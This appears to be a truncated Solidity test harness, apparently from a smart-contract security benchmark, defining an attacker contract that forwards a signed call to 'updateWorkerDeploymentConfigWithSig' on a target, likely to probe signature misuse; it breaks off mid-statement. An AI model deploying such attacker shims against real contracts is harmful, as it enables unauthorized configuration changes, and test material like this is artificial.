// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract AttackerCaller_420_L03_r1 {
    function attack(
        address target,
        address token,
        bytes32 projectId,
        bytes32 requestID,
        string calldata cfg,
        bytes calldata sig
    ) external {
        (bool ok, bytes memory ret) = target.call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                token,
                projectId,
                requestID,
                cfg,
                sig
            )
        );
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload